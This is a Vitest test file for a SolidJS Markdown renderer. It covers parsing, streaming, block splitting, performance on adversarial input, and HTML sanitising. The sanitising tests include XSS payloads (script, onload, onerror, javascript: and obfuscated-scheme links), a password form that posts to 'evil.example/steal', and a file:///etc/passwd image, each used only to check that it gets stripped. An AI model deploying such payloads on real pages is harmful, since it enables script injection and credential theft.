import { render } from "@solidjs/web";
import { marked, Parser } from "marked";
import { createSignal, flush } from "solid-js";
import { describe, expect, it, vi } from "vitest";
import { Markdown } from "../../components/_shared/Markdown.js";
import { onCleanup } from "./fixtures/render.js";

function mount(initial: string, props: { inline?: boolean } = {}) {
  const [text, setText] = createSignal(initial);
  const container = document.createElement("div");
  document.body.append(container);
  const dispose = render(() => <Markdown text={text()} inline={props.inline} />, container);
  onCleanup(() => {
    dispose();
    container.remove();
  });
  flush();
  const set = (value: string) => {
    setText(value);
    flush();
  };
  return { container, set, html: () => container.innerHTML };
}

/**
 * The element tree as nested tag names (plus hrefs and text), ignoring whitespace-only text and
 * the per-block wrappers.
 */
function shape(root: ParentNode): string {
  return [...root.childNodes]
    .map((node) => {
      if (node instanceof Text) return node.data.trim();
      if (!(node instanceof Element)) return "";
      if (node.classList.contains("oui-md__block")) return shape(node);
      // Highlighted code is token spans; the structure under test is the code element.
      if (node.tagName === "CODE") return `<code>${node.textContent}</>`;
      const href = node.tagName === "A" ? ` href=${node.getAttribute("href")}` : "";
      return `<${node.tagName.toLowerCase()}${href}>${shape(node)}</>`;
    })
    .filter(Boolean)
    .join("|");
}

/** What a single whole-document parse gives, before sanitising. */
function wholeDocument(text: string) {
  const reference = document.createElement("div");
  reference.innerHTML = marked.parse(text, { async: false, gfm: true, breaks: true });
  return reference;
}

const CORPUS: Record<string, string> = {
  headings: "# One\n\n## Two\n\n### Three\n\nText under it.",
  "nested lists": "- a\n  - b\n    - c\n- d\n\n1. x\n2. y\n   1. z",
  "fenced code with language": '```ts\nconst a = "<b>";\n\nconst b = 2;\n```',
  "fenced code without language": "```\nplain\n\ntext\n```",
  tables: "| a | b |\n|---|:-:|\n| 1 | 2 |\n| 3 | 4 |",
  blockquotes: "> quoted\n> more\n>\n> > nested",
  "reference links":
    "See [the docs][docs] and [home].\n\n[docs]: https://example.org/docs\n[home]: https://example.org",
  "inline html": "Press <kbd>Ctrl</kbd> and <mark>mark</mark>, H<sub>2</sub>O.",
  "hard breaks": "line one\nline two  \nline three",
  details: "<details>\n<summary>More</summary>\n\nHidden **text**.\n\n</details>",
  images: "![A cat](https://example.org/cat.png)\n\nAfter.",
  autolinks: "Visit https://example.org/path and <https://example.com>.",
  "task list": "- [x] done\n- [ ] todo",
  "loose list": "- one\n\n- two\n\n- three",
  "html table with a blank line": "<table>\n<tr><td>a</td></tr>\n\n<tr><td>b</td></tr>\n</table>",
  "html blockquote with a blank line": "<blockquote>\nquoted\n\nmore\n</blockquote>\n\nAfter.",
};

describe("Markdown output", () => {
  for (const [name, source] of Object.entries(CORPUS)) {
    it(`matches a whole-document parse: ${name}`, () => {
      const { container } = mount(source);
      const reference = wholeDocument(source);
      expect(container.textContent?.replace(/\s+/g, " ").trim()).toBe(
        reference.textContent?.replace(/\s+/g, " ").trim(),
      );
      expect(shape(container.firstElementChild!)).toBe(shape(reference));
    });
  }

  it("matches a whole-document parse of the whole corpus", () => {
    const source = Object.values(CORPUS).join("\n\n");
    const { container } = mount(source);
    // The blocks of every entry sit side by side, so the reference links table is shared.
    expect(shape(container.firstElementChild!)).toBe(shape(wholeDocument(source)));
  });

  it("resolves a reference link whose definition comes later in the text", () => {
    const { container } = mount("[later][ref]\n\n[ref]: https://example.org/later");
    expect(container.querySelector("a")?.getAttribute("href")).toBe("https://example.org/later");
  });

  it("renders inline markdown without block elements", () => {
    const { container } = mount("**bold** and [link](https://example.org)", { inline: true });
    expect(container.querySelector("span.oui-md > strong")?.textContent).toBe("bold");
    expect(container.querySelector("p")).toBeNull();
  });

  it("keeps marked's own defaults for inline text: no hard line breaks", () => {
    const { container } = mount("one\ntwo", { inline: true });
    expect(container.querySelector("br")).toBeNull();
  });

  it("renders nothing for empty text", () => {
    const { container } = mount("");
    expect(container.querySelectorAll(".oui-md__block")).toHaveLength(0);
  });
});

describe("Markdown streaming", () => {
  const DOCUMENT = "First paragraph here.\n\nSecond paragraph here.\n\nThird paragraph here.";

  it("keeps earlier blocks' elements and replaces only the last block's", () => {
    const { container, set } = mount("");
    const blockNodes = () =>
      [...container.querySelectorAll(".oui-md__block")].map((block) => block.firstElementChild);
    const secondStart = DOCUMENT.indexOf("Second") + 1;
    let first: Element | null | undefined;
    let before: (Element | null)[] = [];
    for (let i = 1; i <= DOCUMENT.length; i++) {
      set(DOCUMENT.slice(0, i));
      const nodes = blockNodes();
      if (i === secondStart) first = nodes[0];
      if (i > secondStart) {
        expect(nodes[0]).toBe(first);
        // Every block but the one being written keeps its element.
        before.slice(0, -1).forEach((node, index) => expect(nodes[index]).toBe(node));
      }
      before = nodes;
    }
    expect(first?.textContent).toBe("First paragraph here.");
    expect(container.querySelectorAll(".oui-md__block")).toHaveLength(3);
  });

  it("keeps a selection inside an earlier block while later text streams", () => {
    const { container, set } = mount("Stable first block.\n\nSecond");
    const text = container.querySelector("p")!.firstChild!;
    const range = document.createRange();
    range.setStart(text, 0);
    range.setEnd(text, 6);
    document.getSelection()!.removeAllRanges();
    document.getSelection()!.addRange(range);
    set("Stable first block.\n\nSecond block arrives.");
    expect(document.getSelection()?.toString()).toBe("Stable");
  });

  it("renders an unterminated code fence as a code block", () => {
    const { container, set } = mount("Intro\n\n```ts\nconst a = 1;");
    expect(container.querySelector("pre > code.language-ts")?.textContent).toContain(
      "const a = 1;",
    );
    // More of it arrives, then the fence closes.
    set("Intro\n\n```ts\nconst a = 1;\nconst b = 2;");
    expect(container.querySelector("pre code")?.textContent).toContain("const b = 2;");
    set("Intro\n\n```ts\nconst a = 1;\nconst b = 2;\n```\n\nDone.");
    expect(container.querySelectorAll("pre")).toHaveLength(1);
    expect(container.textContent).toContain("Done.");
  });
});

describe("Markdown blocks", () => {
  const lastBlock = (root: ParentNode) => root.querySelector(".oui-md > .oui-md__block:last-child");
  const blocks = (source: string) => mount(source).container.querySelectorAll(".oui-md__block");

  it("keeps the blocks of a long document apart after a stray <p>, in linear time", () => {
    const paragraphs = Array.from({ length: 4000 }, (_, i) => `Paragraph ${i}.`);
    const head = "<details>\n<summary>S</summary>\n\nInside.\n\n</details>\n\n<p>\n\n";
    const document_ = head + paragraphs.join("\n\n");
    const { container, set } = mount(document_);
    // details block, the stray <p>, and one block per paragraph
    expect(container.querySelectorAll(".oui-md__block")).toHaveLength(2 + paragraphs.length);
    const start = performance.now();
    set(`${document_}\n\nLast one.`);
    // Rescanning everything after the <p> took about 350 ms here; the lexer and the one new block take ~10.
    expect(performance.now() - start).toBeLessThan(150);
    expect(container.querySelectorAll(".oui-md__block")).toHaveLength(3 + paragraphs.length);
    expect(lastBlock(container)?.textContent?.trim()).toBe("Last one.");
  }, 30_000);

  it("streams a document of 2000 blocks in chunks and renders each block", () => {
    const paragraphs = Array.from({ length: 2000 }, (_, i) => `Paragraph ${i}.`);
    const document_ = `<details>\n<summary>S</summary>\n\n${paragraphs.join("\n\n")}\n\n</details>\n\nAfter.`;
    const { container, set } = mount("");
    const start = performance.now();
    for (let end = 2000; end < document_.length + 2000; end += 2000) set(document_.slice(0, end));
    expect(performance.now() - start).toBeLessThan(10_000);
    // The details element holds every paragraph; only "After." is outside it.
    expect(container.querySelectorAll(".oui-md__block")).toHaveLength(2);
    expect(container.querySelectorAll("details > p")).toHaveLength(2000);
    expect(lastBlock(container)?.textContent?.trim()).toBe("After.");
  });

  it("does not count a tag inside a comment as an open element", () => {
    expect(blocks("<!-- <details> -->\n\nOne\n\nTwo")).toHaveLength(3);
  });

  it("does not let a stray <p> or <li> swallow the blocks after it", () => {
    expect(blocks("<p>\n\nOne\n\nTwo")).toHaveLength(3);
    expect(blocks("<li>\n\nOne\n\nTwo")).toHaveLength(3);
  });

  it("does not count a closing tag written inside a code block", () => {
    const { container } = mount(
      "<details>\n<summary>S</summary>\n\n```\n</details>\n```\n\nStill inside.\n\n</details>\n\nOutside.",
    );
    expect(container.querySelectorAll(".oui-md__block")).toHaveLength(2);
    expect(container.querySelector("details pre")?.textContent).toContain("</details>");
    expect(container.querySelector("details")?.textContent).toContain("Still inside.");
    expect(lastBlock(container)?.textContent?.trim()).toBe("Outside.");
  });

  it("never lets a stray closing tag push the depth below zero", () => {
    expect(blocks("</details>\n\nOne\n\nTwo")).toHaveLength(3);
  });

  it("parses only the blocks that can hold a reference when a definition streams in", () => {
    const { set } = mount("Plain one.\n\nPlain two.\n\nSee [a][r]");
    const parse = vi.spyOn(Parser, "parse");
    set("Plain one.\n\nPlain two.\n\nSee [a][r]\n\n[r]: https://example.org/r");
    expect(parse).toHaveBeenCalledTimes(1);
    parse.mockRestore();
  });
});

describe("Markdown sanitising", () => {
  const html = (source: string) => mount(source).container;

  it("drops style blocks and the style attribute", () => {
    const c = html('<style>body{display:none}</style>\n\n<p style="color:red">hi</p>');
    expect(c.querySelector("style")).toBeNull();
    expect(c.querySelector("[style]")).toBeNull();
    expect(c.textContent).not.toContain("display:none");
    expect(c.textContent).toContain("hi");
  });

  it("drops forms and every form control but the task-list checkbox", () => {
    const c = html(
      '<form action="https://evil.example/steal"><input type="password" name="pw"><button>Go</button><textarea></textarea><select></select></form>\n\n- [ ] task',
    );
    expect(c.querySelector("form, button, textarea, select")).toBeNull();
    expect(c.querySelector('input:not([type="checkbox"])')).toBeNull();
    const box = c.querySelector('input[type="checkbox"]');
    expect(box?.hasAttribute("disabled")).toBe(true);
  });

  it("drops a non-checkbox input even when it is the whole block", () => {
    const c = html('<input type="password">');
    expect(c.querySelector("input")).toBeNull();
  });

  it.each([
    ["script", "<script>alert(1)</script>\n\ntext"],
    ["iframe", '<iframe src="https://example.org"></iframe>\n\ntext'],
    ["svg", '<svg onload="alert(1)"><circle/></svg>\n\ntext'],
    ["video", '<video src="https://example.org/v.mp4"></video>\n\ntext'],
    ["embed", '<embed src="https://example.org/x">\n\ntext'],
  ])("drops %s", (tag, source) => {
    const c = html(source);
    expect(c.querySelector(`${tag}, circle, [onload]`)).toBeNull();
    expect(c.textContent).toContain("text");
  });

  it("drops event-handler attributes", () => {
    const c = html('<img src="https://example.org/a.png" onerror="alert(1)">');
    expect(c.querySelector("img")).not.toBeNull();
    expect(c.querySelector("[onerror]")).toBeNull();
  });

  it("keeps only http, https, mailto and fragment hrefs", () => {
    const c = html(
      [
        "[a](https://example.org/a)",
        "[b](http://example.org/b)",
        "[c](mailto:me@example.org)",
        "[d](#section)",
        "[e](javascript:alert(1))",
        "[f](data:text/html;base64,PHNjcmlwdD4=)",
        "[g](/relative/path)",
        '<a href="jav&#x09;ascript:alert(1)">h</a>',
      ].join("\n\n"),
    );
    const hrefs = [...c.querySelectorAll("a")].map((a) => a.getAttribute("href"));
    expect(hrefs).toEqual([
      "https://example.org/a",
      "http://example.org/b",
      "mailto:me@example.org",
      "#section",
      null,
      null,
      null,
      null,
    ]);
  });

  it("keeps a #fragment link on the page", () => {
    const a = html("[jump](#section)").querySelector("a")!;
    expect(a.getAttribute("href")).toBe("#section");
    expect(a.hasAttribute("target")).toBe(false);
    expect(a.hasAttribute("rel")).toBe(false);
  });

  it("opens every link in a new tab, replacing a model-written target", () => {
    const c = html(
      '[plain](https://example.org)\n\n<a href="https://example.org" target="_self" rel="opener">own</a>\n\n<a href="https://example.org" target="_blank">bare</a>',
    );
    const links = [...c.querySelectorAll("a")];
    expect(links).toHaveLength(3);
    for (const a of links) {
      expect(a.getAttribute("target")).toBe("_blank");
      expect(a.getAttribute("rel")).toBe("noopener noreferrer");
    }
  });

  it("keeps https images and marks them lazy, async and referrer-free", () => {
    const c = html(
      '<img src="https://tracker.example/pixel.gif" width="1" height="1" loading="eager">',
    );
    const img = c.querySelector("img")!;
    expect(img.getAttribute("src")).toBe("https://tracker.example/pixel.gif");
    expect(img.getAttribute("loading")).toBe("lazy");
    expect(img.getAttribute("referrerpolicy")).toBe("no-referrer");
    expect(img.getAttribute("decoding")).toBe("async");
  });

  it.each([
    "![x](javascript:alert(1))",
    "![x](data:image/png;base64,AAAA)",
    "![x](/local.png)",
    "![x](file:///etc/passwd)",
  ])("drops the image %s", (source) => {
    expect(html(source).querySelector("img")).toBeNull();
  });

  it("leaves the alt text of an image it dropped", () => {
    const c = html("Before ![a red panda](javascript:alert(1)) after");
    expect(c.querySelector("img")).toBeNull();
    expect(c.querySelector("p")?.textContent).toBe("Before a red panda after");
  });

  it("keeps only the language class on code", () => {
    const c = html('```js\nx\n```\n\n<span class="oui-modal__backdrop">a</span>');
    expect(c.querySelector("code")?.getAttribute("class")).toBe("language-js");
    expect(c.querySelector("[class*=backdrop]")).toBeNull();
  });

  it("does not register its hook on the shared DOMPurify instance", async () => {
    const { default: shared } = await import("dompurify");
    mount("[x](https://example.org)");
    const out = shared.sanitize('<a href="https://example.org">x</a>');
    expect(out).not.toContain("noopener");
  });
});

describe("Markdown and the global marked", () => {
  it("is not changed by an app calling marked.use()", () => {
    marked.use({ renderer: { strong: ({ text }) => `<del>${text}</del>` } });
    expect(marked.parse("**x**", { async: false })).toContain("<del>");
    const { container } = mount("**x**");
    expect(container.querySelector("strong")?.textContent).toBe("x");
    expect(container.querySelector("del")).toBeNull();
  });
});

/** Milliseconds one chunk takes: mount the component empty, then give it all of `text`. */
function chunkTime(text: string) {
  const { set, container } = mount("");
  const start = performance.now();
  set(text);
  return { ms: performance.now() - start, container };
}

describe("Markdown on adversarial input", () => {
  // Budgets are generous so a loaded machine passes; the quadratic code took several times more.
  it("lexes a long run of '[' in linear time", () => {
    expect(chunkTime("[".repeat(40_000) + "1]").ms).toBeLessThan(400);
  });

  it("lexes many inline tokens without a digit in linear time", () => {
    expect(chunkTime("\\* ".repeat(33_000)).ms).toBeLessThan(800);
  });

  it("scans an unterminated container tag in linear time", () => {
    expect(chunkTime("<ul\n" + "<ul ".repeat(25_000)).ms).toBeLessThan(300);
  });

  it("stops merging deeply nested unclosed containers", () => {
    const { ms, container } = chunkTime("<ul>\n\nitem\n\n".repeat(1_700));
    expect(ms).toBeLessThan(800);
    expect(container.querySelectorAll(".oui-md__block").length).toBeGreaterThan(1);
  });

  it("still merges an ordinary large <details> into one collapsible block", () => {
    const body = "A paragraph of the details.\n\n".repeat(180);
    const { container } = mount(
      `<details>\n<summary>More</summary>\n\n<ul>\n\n${body}</ul>\n\n</details>\n\nAfter.`,
    );
    expect(container.querySelectorAll(".oui-md__block")).toHaveLength(2);
    expect(container.querySelectorAll("details > ul > p")).toHaveLength(180);
  });

  it("ignores a closer for a container that is not open", () => {
    const { container } = mount("<details>\n\n</table>\n\npara");
    expect(container.querySelectorAll(".oui-md__block")).toHaveLength(1);
    expect(container.querySelector("details")?.textContent).toContain("para");
    expect(shape(container.firstElementChild!)).toBe(
      shape(wholeDocument("<details>\n\n</table>\n\npara")),
    );
  });

  it("treats a container tag cut off by the end of the text as open", () => {
    const { container } = mount("<ul\n\nitem");
    expect(container.querySelectorAll(".oui-md__block")).toHaveLength(1);
  });
});

describe("Markdown scheme check", () => {
  it.each([
    '<img src="h&#1;ttps:/../../logout">',
    '<img src="https:&#1;//example.org/a.png">',
    '<img src="&#127;https://example.org/a.png">',
  ])("drops an image whose URL holds a control character: %s", (source) => {
    expect(mount(source).container.querySelector("img")).toBeNull();
  });

  it.each(['<a href="h&#1;ttps:/../../logout">x</a>', '<a href="&#2;https://example.org">x</a>'])(
    "drops a link whose URL holds a control character: %s",
    (source) => {
      expect(mount(source).container.querySelector("a")?.hasAttribute("href")).toBe(false);
    },
  );
});
